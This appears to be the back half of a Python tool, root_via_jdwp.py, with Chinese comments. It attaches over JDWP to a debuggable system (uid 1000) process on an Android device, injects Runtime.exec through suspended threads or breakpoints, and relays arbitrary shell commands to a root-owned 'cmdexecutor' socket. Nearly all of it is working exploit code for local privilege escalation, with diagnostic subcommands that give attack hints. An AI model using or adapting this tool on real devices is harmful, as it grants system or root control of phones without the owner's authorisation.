        reqid = j.set_breakpoint(rt, mid)
        if verbose:
            print(_c("[*] 断点已设：%s#%s%s (req=%d)" % (cls, meth, msig, reqid), DIM),
                  file=sys.stderr)
        if trigger:
            if verbose:
                print(_c("[*] 触发：%s" % trigger, DIM), file=sys.stderr)
            # 必须后台发，不能同步等。am broadcast 会等广播处理完成，而接收方
            # 一旦命中我们的断点就被挂起 —— 同步等就是自己跟自己死锁，
            # 表现是 am 静默卡 30s（连 "Broadcasting:" 都打不出来）。
            proc = subprocess.Popen(trigger, shell=True, stdout=subprocess.PIPE,
                                    stderr=subprocess.STDOUT, text=True)
        pkt = j.wait_packet(timeout)
        if not pkt or pkt[0] != "event":
            # 断点没中时，才去收触发命令的输出，看它自己报了什么
            msg = ""
            if proc is not None:
                try:
                    msg = (proc.communicate(timeout=2)[0] or "").strip()
                except subprocess.TimeoutExpired:
                    proc.kill()
                if msg and verbose:
                    for line in msg.splitlines()[:6]:
                        print(_c("    | %s" % line, DIM), file=sys.stderr)
            if "Permission Denial" in msg or "not allowed to send broadcast" in msg:
                raise RuntimeError(
                    "触发广播被系统拒绝（protected broadcast），shell 发不出去：\n  %s\n"
                    "  改用自定义 action：am broadcast -a me.phh.update -n me.phh.treble.app/.Starter"
                    % msg.splitlines()[0])
            raise RuntimeError("%.0fs 内断点没命中（触发命令没生效）" % timeout)
        _policy, ev = _parse_composite(pkt[3])
        if not ev:
            raise RuntimeError("收到事件，但不是我们设的断点")
        kind, _req, ev_tid = ev
        if verbose:
            print(_c("[*] 断点命中：kind=%d thread=0x%x" % (kind, ev_tid), DIM),
                  file=sys.stderr)

        tid = _pick_invoke_thread(j, ev_tid)
        if tid != ev_tid and verbose:
            print(_c("    事件线程 0x%x 不在 AllThreads，改用被挂起的 0x%x"
                     % (ev_tid, tid), YEL), file=sys.stderr)

        try:
            _exec_on_debug_thread(j, tid, cmd_string, verbose)
        except Exception as e:
            raise BreakpointHitFailed(
                "断点已命中（thread=0x%x），但注入失败：%s" % (ev_tid, e))
    finally:
        # 顺序很重要：先删请求（否则 resume 后线程会重新命中同一位置），
        # 再解挂命中线程，最后放开 VM。
        # 只发 VM.Resume 在 ART 上有时不生效，残留 suspend 会让断开连接时
        # 进程被 abort —— 现象就是 app 崩掉、pid 变。
        if proc is not None and proc.poll() is None:
            proc.kill()
        if j is not None:
            if reqid is not None:
                j.clear_breakpoint(reqid)
            try:
                if ev_tid is not None:
                    j.thread_resume(ev_tid)
            except Exception:
                pass
            try:
                j.resume()
            except Exception:
                pass
        time.sleep(0.15)
        s.close()


# 断点候选链。主候选（app 自己的 receiver）经常根本没被加载 —— Starter 是
# receiver，只有收到 BOOT_COMPLETED 才实例化。
#   ActivityThread#handleReceiver：广播到达 app 进程后的第一个落点，所在类
#     在进程启动时就已加载；只在收广播时命中，不刷屏。
#   Handler#dispatchMessage：所有消息派发的必经之路，兜底用，但高频。
BP_FALLBACKS = ("android.app.ActivityThread#handleReceiver",
                "android.os.Handler#dispatchMessage")


def jdwp_exec_breakpoint(host, port, cmd_string, break_on, trigger=None,
                         timeout=20.0, verbose=False):
    """断点触发式注入：等目标线程真的停在 Java 断点上，再在它上面 invoke。

    这是 ART 上唯一稳的路径 —— 命中事件里的线程停在 Java 指令上，状态必为
    kSuspended，不存在「线程在 native 里挂不住、invoke 报 INVALID_THREAD」的问题。
    主候选失败时自动退到 BP_FALLBACKS。
    """
    cands = [break_on] + [b for b in BP_FALLBACKS if b != break_on]
    errs = []
    for i, bp in enumerate(cands):
        try:
            _breakpoint_once(host, port, cmd_string, bp, trigger,
                             timeout if i == 0 else min(timeout, 12.0), verbose)
            return
        except JdwpUnavailable:
            raise
        except BreakpointHitFailed:
            # 命中点是对的，问题出在命中之后。换候选只会再连一次可能已经挂掉的
            # VM，把进程再搞崩一遍，所以直接上抛，把原始错误原样带给用户。
            raise
        except Exception as e:
            errs.append("%s → %s" % (bp, e))
            if verbose and i + 1 < len(cands):
                print(_c("[*] %s 不成（%s），换下一个断点候选" % (bp, e), YEL),
                      file=sys.stderr)
            # ART 只接受一个 debugger，上一个连接必须彻底释放才能再连
            time.sleep(0.6)
    raise RuntimeError("断点候选全部失败：\n  " + "\n  ".join(errs))



def jdwp_exec(host, port, cmd_string, thread=None, vm_suspend=False,
              hold=0.0, dispose=False, verbose=False):
    """在目标进程里执行 Runtime.getRuntime().exec(cmd_string)。

    默认只挂起「一个」线程来做 invoke（ThreadReference.Suspend），
    不用 VM.Suspend —— 全局挂起 + 断开连接是上次应用闪退的原因。

    hold > 0：执行完先不断开，保持连接 N 秒，用于排查 detach 副作用。
    dispose：协议规定的 VM.Dispose，但它的语义是「关掉目标 VM」，
             在 ART 上等同于杀进程，只在明确需要时开。
    """
    s, why = handshake_probe(host, port)
    if s is None:
        raise JdwpUnavailable(why)
    s.settimeout(15)
    try:
        j = Jdwp(s, handshake=False)   # 握手已经在 handshake_probe 里做过了
        rt = j.class_by_sig("Ljava/lang/Runtime;")
        m_get = j.find_method(rt, "getRuntime", "()Ljava/lang/Runtime;")
        m_exec = j.find_method(rt, "exec", "(Ljava/lang/String;)Ljava/lang/Process;")
        sid = j.create_string(cmd_string)

        if vm_suspend:
            _exec_vm_suspend(j, rt, m_get, m_exec, sid, thread)
        else:
            try:
                _exec_on_some_thread(j, rt, m_get, m_exec, sid, thread, verbose)
            except ThreadInvokeUnsupported as first:
                # 全部线程「挂起受理」却一律拒绝 invoke —— 这些线程都停在 native
                # （epoll_wait / futex），ART 没法在 native 线程上执行 Java 方法。
                # 以前这里会自动退回 VM.Suspend，但那会把 persistent 应用挂死后
                # 崩掉（现象：pid 变化、am 命令卡几十秒），所以不再自动退回。
                raise RuntimeError(
                    "%s\n"
                    "  → 所有线程挂起后仍拒绝 invoke，说明它们都停在 native，\n"
                    "    ART 无法在 native 线程上执行 Java 方法。VM.Suspend 同样不行，\n"
                    "    而且会把 persistent 应用挂死崩溃，所以不再自动退回。\n"
                    "    请走断点（命中线程一定停在 Java 指令上）：\n"
                    "      --break-on android.os.Handler#dispatchMessage \\\n"
                    "      --trigger 'adb shell am broadcast -a me.phh.update -n me.phh.treble.app/.Starter'" % first)

        if hold:
            time.sleep(hold)
        if dispose:
            j.dispose()
    finally:
        time.sleep(0.15)                   # 给最后一个回复包留出处理时间再断开
        s.close()


# ---------------------------------------------------------------- 协议编解码

def build_frame(pid: int, command: str) -> bytes:
    payload = ("%d|%s" % (pid, command)).encode("utf-8")
    if len(payload) > MAX_PAYLOAD:
        raise ValueError(
            "请求超长：%d 字节 > %d（readbuf 上限，含 pid 前缀）"
            % (len(payload), MAX_PAYLOAD))
    return struct.pack("<H", len(payload)) + payload


def parse_reply(data: bytes) -> bytes:
    if len(data) < 2:
        return b""
    n = struct.unpack("<H", data[:2])[0]
    return data[2:2 + n]


# ---------------------------------------------------------------- 主链路

def jdwp_list(adb: Adb, wait: float = 5.0) -> set[str]:
    """`adb jdwp` 在多数 adbd 上是「流式」的：打印完列表不断开，会一直挂着。

    所以不能直接 subprocess.run 等它退出，必须自己读、到点就杀；
    拿到的可能是完整列表，也可能只是前半段 —— 调用方不要把它当权威。
    """
    pids: set[str] = set()
    try:
        p = subprocess.Popen(adb.prefix + ["jdwp"], stdout=subprocess.PIPE,
                             stderr=subprocess.DEVNULL, text=True)
    except OSError:
        return pids

    def reader():
        try:
            for line in p.stdout:
                s = line.strip()
                if s.isdigit():
                    pids.add(s)
        except Exception:
            pass

    t = threading.Thread(target=reader, daemon=True)
    t.start()
    try:
        p.wait(timeout=wait)
    except subprocess.TimeoutExpired:
        p.kill()
        try:
            p.wait(timeout=2)
        except subprocess.TimeoutExpired:
            pass
    t.join(timeout=1)
    return pids


def uid_of(adb: Adb, pid: str) -> str | None:
    out = adb.shell("cat /proc/%s/status 2>/dev/null | grep -m1 Uid" % pid)
    f = out.split()
    return f[1] if len(f) > 1 else None


def bridge_candidates(adb: Adb, pkg: str, pid_override: str | None = None):
    """返回按优先级排好的 [(pid, 说明), ...]。列表可能为空。"""
    if pid_override:
        uid = uid_of(adb, str(pid_override))
        return [(str(pid_override), "手动指定 uid=%s" % (uid or "?"))]

    listing = jdwp_list(adb)
    cands: list[tuple[str, str]] = []

    def add(pid: str, why: str):
        if pid and all(pid != c[0] for c in cands):
            cands.append((pid, why))

    if pkg:
        pids = adb.shell("pidof %s" % pkg).split()
        if not pids:
            # 进程没起，顺手拉一把；失败也不致命
            adb.shell("am start -n %s/.SettingsActivity >/dev/null 2>&1" % pkg, timeout=20)
            time.sleep(1.5)
            pids = adb.shell("pidof %s" % pkg).split()
        for p in pids:
            uid = uid_of(adb, p)
            if uid == "1000":
                add(p, "%s uid=1000%s" % (pkg, " (jdwp)" if p in listing else ""))

    # 退一步：jdwp 列表里 uid=1000 的进程全收进来
    for p in sorted(listing, key=lambda x: int(x) if x.isdigit() else 0):
        if p.isdigit() and uid_of(adb, p) == "1000":
            add(p, "扫描命中 uid=1000")

    return cands


def find_bridge(adb: Adb, pkg: str, pid_override: str | None = None):
    cands = bridge_candidates(adb, pkg, pid_override)
    if not cands:
        raise RuntimeError(
            "找不到 uid=1000 的 debuggable 进程。可选做法：\n"
            "  1) 让 %s 进程跑起来：adb shell am start -n %s/.SettingsActivity\n"
            "  2) 显式指定：--pid <pid>" % (pkg, pkg))
    return cands[0]


def prepare(adb: Adb, frame: bytes):
    script = SEND_SH.format(sock=SOCK_PATH)
    tmp = "/tmp/ce_send.sh"
    with open(tmp, "w", newline="\n") as f:
        f.write(script)
    tmpf = "/tmp/ce_frame.bin"
    with open(tmpf, "wb") as f:
        f.write(frame)

    adb.shell("mkdir -p %s" % TMP)
    adb.push(tmpf, F_FRAME)
    adb.push(tmp, F_SCRIPT)
    # 脚本要可执行；回复文件预先建好并放开写权限（uid1000 需要能截断它）
    adb.shell("chmod 755 %s; : > %s; chmod 666 %s"
              % (F_SCRIPT, F_REPLY, F_REPLY))
    os.unlink(tmp)
    os.unlink(tmpf)


def run_via_bridge(adb: Adb, candidates, command: str,
                   timeout: float = 30.0, verbose=False, caller_pid=None,
                   hold: float = 0.0, thread=None, vm_suspend=False,
                   dispose=False, break_on=None, trigger=None):
    """依次尝试候选桥接进程，谁先成功用谁。"""
    last = None
    for pid, why in candidates:
        caller = str(caller_pid or pid)
        try:
            frame = build_frame(int(caller), command)
            prepare(adb, frame)
            if verbose:
                print(_c("[*] 尝试桥接 pid=%s (%s) caller-pid=%s" % (pid, why, caller), DIM),
                      file=sys.stderr)
            return _attempt(adb, pid, timeout, verbose, hold, thread, vm_suspend,
                            dispose, break_on, trigger)
        except Exception as e:
            last = e
            if verbose:
                print(_c("    %s -> %s" % (pid, e), YEL), file=sys.stderr)
    if last is None:
        raise RuntimeError("没有可用的桥接进程")
    raise last


def _attempt(adb: Adb, bridge_pid: str, timeout: float, verbose=False, hold=0.0,
             thread=None, vm_suspend=False, dispose=False, break_on=None,
             trigger=None):
    if not adb.shell("[ -d /proc/%s ] && echo y" % bridge_pid):
        raise RuntimeError("pid %s 已退出（连接前就被回收）" % bridge_pid)

    port = _free_port()
    adb.run("forward", "tcp:%d" % port, "jdwp:%s" % bridge_pid, timeout=15)
    try:
        adb.shell(": > %s" % F_REPLY)      # 清掉上一轮残留
        payload = "sh %s %s %s" % (F_SCRIPT, F_FRAME, F_REPLY)
        try:
            jdwp_exec("127.0.0.1", port, payload, thread=thread, vm_suspend=vm_suspend,
                      hold=hold, dispose=dispose, verbose=verbose)
        except JdwpUnavailable as e:
            raise RuntimeError("pid %s 的 JDWP 不可用\n%s" % (bridge_pid, _jdwp_hint(adb, e.why)))
        except (JdwpError, ConnectionError, OSError, RuntimeError) as first:
            if not break_on:
                raise RuntimeError("pid %s 注入失败（%s）" % (bridge_pid, first))
            if verbose:
                print(_c("[*] 临时挂起方式失败，改走断点触发：%s" % first, YEL), file=sys.stderr)
            try:
                jdwp_exec_breakpoint("127.0.0.1", port, payload, break_on, trigger,
                                     timeout=max(20.0, timeout / 2), verbose=verbose)
            except JdwpUnavailable as e:
                raise RuntimeError("pid %s 的 JDWP 不可用\n%s"
                                   % (bridge_pid, _jdwp_hint(adb, e.why)))
            except BreakpointHitFailed as second:
                # 断点命中说明类加载、方法查找、事件投递全通了，只是最后一步没成。
                # 这种错误最值钱，别用"临时挂起失败"那堆噪音盖住它。
                raise RuntimeError("pid %s 断点已命中，但注入失败：\n  %s"
                                   % (bridge_pid, second))
            except Exception as second:
                raise RuntimeError("pid %s 注入失败\n  临时挂起：%s\n  断点触发：%s"
                                   % (bridge_pid, first, second))
        return _collect(adb, timeout, verbose)
    finally:
        adb.run("forward", "--remove", "tcp:%d" % port, timeout=15)


def _jdwp_hint(adb: Adb, why: str) -> str:
    if why.startswith("refused"):
        return "  连接被拒绝：adb forward 没建立（检查 adb devices / 重插 USB）"
    return ("  端口能连上但握手被立刻关闭，三种可能：\n"
            "    a) 已被别的调试器占用（Android Studio、上次脚本残留、am set-debug-app -w）\n"
            "       → adb forward --remove-all && adb shell am clear-debug-app\n"
            "    b) 这个 pid 其实不可调试（装的是 release APK）\n"
            "       → adb shell dumpsys package <pkg> | grep -i DEBUGGABLE\n"
            "    c) pid 刚被回收/重启，你连的是旧号\n"
            "       → 重新 pidof，或直接跑 doctor")


def _collect(adb: Adb, timeout: float, verbose=False):
    deadline = time.time() + timeout
    size = 0
    while time.time() < deadline:
        out = adb.shell("stat -c %%s %s 2>/dev/null || wc -c < %s" % (F_REPLY, F_REPLY))
        digits = "".join(ch for ch in out if ch.isdigit())
        size = int(digits) if digits else 0
        if size >= 2:
            break
        time.sleep(0.3)
    if size < 2:
        raise TimeoutError("没等到回复：桥接进程没跑起来，或 nc -U 全部失败")
    r = adb.run("exec-out", "cat", F_REPLY, timeout=30, binary_out=True)
    return parse_reply(r.stdout or b"")


def _free_port():
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    p = s.getsockname()[1]
    s.close()
    return p


# ---------------------------------------------------------------- doctor

def cmd_doctor(adb: Adb, pkg: str) -> int:
    print(_c("== 设备 ==", CYN))
    print("  model      : %s" % adb.shell("getprop ro.product.model"))
    print("  build      : %s / %s" % (adb.shell("getprop ro.build.type"),
                                      adb.shell("getprop ro.debuggable")))
    print("  selinux    : %s" % adb.shell("getenforce"))

    st = adb.shell("ls -lZ %s 2>&1" % SOCK_PATH)
    print("  socket     : %s" % st)
    daemon = adb.shell("ps -A -o PID,USER,NAME 2>/dev/null | grep -w [c]mdexecutor")
    print("  daemon     : %s" % (daemon or "(未运行)"))

    uid_line = adb.shell("id")
    print("  adb shell  : %s" % uid_line.strip())

    print(_c("== 判定 ==", CYN))
    if "root system" in st or "root  system" in st:
        print("  socket 属主 root:system，权限 0660")
        print("  adb shell 是 uid 2000，既非属主也不在 system 组 → connect() 必然 EACCES")
        print("  这与 SELinux 无关（当前 %s），permissive 也救不了 DAC" % adb.shell("getenforce"))
        print("  必须换 uid：1000(system) 或 0(root)")

    print(_c("== 可用桥接进程 ==", CYN))
    cands = bridge_candidates(adb, pkg)
    if not cands:
        print("  %s 找不到 uid=1000 的 debuggable 进程" % _c("FAIL", RED))
        print("  尝试启动：adb shell am start -n %s/.SettingsActivity" % pkg)
        return 1
    for pid, why in cands[:5]:
        print("  %s pid=%s  %s" % (_c("OK", GRN), pid, why))

    print(_c("== 建议 ==", CYN))
    print("  adb root 不可用（ro.debuggable=%s），改走 JDWP 桥接：" % adb.shell("getprop ro.debuggable"))
    print("  python3 root_via_jdwp.py exec 'id'")
    return 0


def cmd_diag(adb: Adb, pkg: str, pid: str | None = None) -> int:
    """专门查「明明是 debug 应用，JDWP 却握不上手」。"""
    print(_c("== 目标进程 ==", CYN))
    ps = adb.shell("ps -A -o PID,UID,NAME 2>/dev/null | grep -w [%s]%s" % (pkg[:1], pkg[1:]))
    print("  ps         : %s" % (ps or "(没找到)"))
    cands = bridge_candidates(adb, pkg, pid)
    if not cands:
        print("  %s 没有 uid=1000 的候选进程" % _c("FAIL", RED))
        return 1
    target = cands[0][0]
    print("  目标 pid   : %s (%s)" % (target, cands[0][1]))
    print("  存活       : %s" % ("yes" if adb.shell("[ -d /proc/%s ] && echo y" % target) else "no"))
    print("  uid        : %s" % (uid_of(adb, target) or "?"))

    print(_c("== JDWP ==", CYN))
    listing = jdwp_list(adb)
    print("  adb jdwp   : %s" % (" ".join(sorted(listing, key=int)) or "(空)"))
    print("  含本 pid   : %s" % ("yes" if target in listing else _c("no  <- 运行时没开 JDWP", RED)))

    port = _free_port()
    why = None
    adb.run("forward", "tcp:%d" % port, "jdwp:%s" % target, timeout=15)
    try:
        s, why = handshake_probe("127.0.0.1", port, retries=2)
        if s:
            s.close()
            print("  handshake  : %s" % _c("ok", GRN))
        else:
            print("  handshake  : %s" % _c(why, RED))
    finally:
        adb.run("forward", "--remove", "tcp:%d" % port, timeout=15)

    print(_c("== 包标记 ==", CYN))
    flags = adb.shell("dumpsys package %s 2>/dev/null | grep -m1 'flags=' " % pkg)
    print("  %s" % (flags.strip() or "(取不到)"))
    print("  DEBUGGABLE : %s" % ("yes" if "DEBUGGABLE" in flags.upper() else _c("未声明", RED)))
    print("  ro.debuggable : %s" % adb.shell("getprop ro.debuggable"))

    print(_c("== 现有转发（可能残留占用） ==", CYN))
    print("  %s" % (adb.run("forward", "--list", timeout=10).stdout.strip() or "(无)"))

    print(_c("== 判断 ==", CYN))
    if why and why.startswith("closed"):
        print("  端口通、握手即断 —— ART 只接受一个 JDWP 客户端，先清占用：")
        print("    adb forward --remove-all && adb shell am clear-debug-app")
        print("    再关掉 Android Studio 的 Attach Debugger 窗口，然后重跑")
    elif why and why.startswith("refused"):
        print("  连不上转发端口 —— adb 链路问题，先 adb kill-server && adb devices")
    elif target not in listing and "DEBUGGABLE" not in flags.upper():
        print("  该 APK 实际不可调试（安装的是 release 版本），换 debug 包或换桥接进程")
    return 0


def cmd_threads(adb: Adb, pkg: str, pid=None) -> int:
    """列出目标进程的线程及其状态 —— 排查 INVALID_THREAD(10) 用。"""
    cands = bridge_candidates(adb, pkg, pid)
    if not cands:
        print(_c("找不到可用的桥接进程", RED))
        return 1
    target = cands[0][0]
    port = _free_port()
    adb.run("forward", "tcp:%d" % port, "jdwp:%s" % target, timeout=15)
    s = None
    try:
        s, why = handshake_probe("127.0.0.1", port)
        if s is None:
            print(_c("握手失败: %s" % why, RED))
            return 1
        s.settimeout(15)
        j = Jdwp(s, handshake=False)
        info = j.threads_info()
        print(_c("== pid %s 的线程（%d 个，ZOMBIE / JDWP 内部线程已过滤） ==" % (target, len(info)), CYN))
        for tid, name, st in info:
            print("  %s 0x%-16x %-26s %s"
                  % ("*" if name == "main" else " ", tid, name or "?",
                     THREAD_STATUS.get(st, str(st))))
        print("\n  invoke 会依次尝试：main → RUNNING → 其它（可用 --thread 指定）")
        return 0
    finally:
        if s:
            s.close()
        adb.run("forward", "--remove", "tcp:%d" % port, timeout=15)


# ---------------------------------------------------------------- main

_VALUE_OPTS = {"-s", "--serial", "--adb", "--pkg", "--pid", "--caller-pid",
               "--timeout", "--thread", "--break-on", "--trigger", "--hold",
               "--bp-policy"}
_ACTIONS = ("doctor", "diag", "threads", "exec", "probe")


def _normalize_argv(argv):
    """漏写 action 时自动补 exec。

    `root_via_jdwp.py -v --break-on X 'id > /a.txt'` 这种写法很自然，但 argparse
    会把命令当成非法 action 直接报错。这里先扫一遍，找到第一个非选项参数，
    如果它不是 action 就在它前面插一个 exec。
    """
    out = [argv[0]]
    i, n = 1, len(argv)
    while i < n:
        a = argv[i]
        if a.startswith("-"):
            out.append(a)
            if "=" not in a and a in _VALUE_OPTS and i + 1 < n:
                out.append(argv[i + 1])
                i += 2
                continue
            i += 1
            continue
        if a not in _ACTIONS:
            out.append("exec")
        out.extend(argv[i:])
        return out
    return out


def main() -> int:
    ap = argparse.ArgumentParser(description="经 uid=1000 的 debuggable 进程调用 cmdexecutor")
    ap.add_argument("action", nargs="?", default="exec",
                    choices=["doctor", "diag", "threads", "exec", "probe"])
    ap.add_argument("cmd", nargs="*", help="要执行的命令（可带引号）")
    ap.add_argument("-s", "--serial")
    ap.add_argument("--adb", default="adb")
    ap.add_argument("--pkg", default=DEFAULT_PKG)
    ap.add_argument("--pid", help="直接指定桥接进程 pid")
    ap.add_argument("--caller-pid", help="报文里的调用者 pid（默认用桥接进程自己的 pid）")
    ap.add_argument("--timeout", type=float, default=30.0)
    ap.add_argument("--thread", help="指定用来执行 invoke 的线程名（默认 main，失败自动换）")
    ap.add_argument("--vm-suspend", action="store_true",
                    help="退回 VM.Suspend 全局挂起（默认只挂单线程，风险更低）")
    ap.add_argument("--break-on", default=DEFAULT_PKG + ".Starter#onReceive",
                    help="两条临时挂起路径都失败时，用这个断点触发注入（类名#方法名）")
    ap.add_argument("--trigger", help="断点设好后执行的触发命令（默认发 me.phh.update 到 .Starter）")
    ap.add_argument("--bp-policy", type=int, choices=(1, 2), default=1,
                    help="断点挂起策略：1=只挂命中线程（默认）2=挂起整个 VM")
    ap.add_argument("--no-breakpoint", action="store_true", help="关闭断点兜底")
    ap.add_argument("--dispose", action="store_true",
                    help="结束时发 VM.Dispose —— 语义是关掉目标 VM，可能杀进程，慎用")
    ap.add_argument("--hold", type=float, default=0.0,
                    help="执行完保持 JDWP 连接 N 秒再 detach（默认 0，立即释放）")
    ap.add_argument("-v", "--verbose", action="store_true")
    a = ap.parse_args(_normalize_argv(sys.argv)[1:])
    # `exec exec 'id'`：action 写了两次，第二个会变成命令的第一个词
    if len(a.cmd) > 1 and a.cmd[0] in _ACTIONS:
        a.cmd = a.cmd[1:]
    global BP_POLICY
    BP_POLICY = a.bp_policy

    if not shutil.which(a.adb) and not os.path.exists(a.adb):
        print("找不到 adb: %s" % a.adb, file=sys.stderr)
        return 2

    serial = a.serial or first_device(a.adb)
    adb = Adb(serial, a.adb)

    if a.action == "doctor":
        return cmd_doctor(adb, a.pkg)
    if a.action == "diag":
        return cmd_diag(adb, a.pkg, a.pid)
    if a.action == "threads":
        return cmd_threads(adb, a.pkg, a.pid)

    cmd = " ".join(a.cmd) if a.cmd else DEFAULT_CMD
    if a.action == "probe":
        cmd = "id; echo ---; ls -ld /data/adb 2>/dev/null"

    cands = bridge_candidates(adb, a.pkg, a.pid)
    if not cands:
        print(_c("[!] 找不到 uid=1000 的 debuggable 进程，先用 doctor 看设备状态", RED),
              file=sys.stderr)
        return 1

    if a.verbose:
        print(_c("[*] 候选: %s" % ", ".join("%s(%s)" % c for c in cands), DIM), file=sys.stderr)
        print(_c("[*] $ %s" % cmd, DIM), file=sys.stderr)

    break_on = None if a.no_breakpoint else a.break_on
    trigger = a.trigger
    if break_on and not trigger:
        # 注意不能用 MY_PACKAGE_REPLACED / BOOT_COMPLETED：它们是 protected broadcast，
        # shell(uid 2000) 发送会被系统直接拒（Permission Denial），am 退出码还是 0。
        # Starter 的 manifest 里自带 me.phh.update 这个自定义 action，随便发。
        trigger = ("%s shell am broadcast -a me.phh.update -n %s/.Starter"
                   % (" ".join(adb.prefix), a.pkg))

    try:
        out = run_via_bridge(adb, cands, cmd, a.timeout, a.verbose, a.caller_pid,
                             a.hold, a.thread, a.vm_suspend, a.dispose,
                             break_on, trigger)
    except (TimeoutError, RuntimeError, ValueError, ConnectionError, OSError) as e:
        print(_c("[!] %s" % e, RED), file=sys.stderr)
        if a.verbose:
            tail = adb.shell("logcat -d -b crash -t 60 2>/dev/null | tail -30", timeout=30)
            if tail:
                print(_c("--- crash buffer ---", DIM), file=sys.stderr)
                print(tail, file=sys.stderr)
        return 1

    text = out.decode("utf-8", "replace")
    if not text.strip():
        print(_c("[!] 空回复：命令不存在，或输出全在 stderr（守护进程只捕获 stdout）", YEL))
    sys.stdout.write(text if (not text or text.endswith("\n")) else text + "\n")
    return 0


if __name__ == "__main__":
    sys.exit(main())
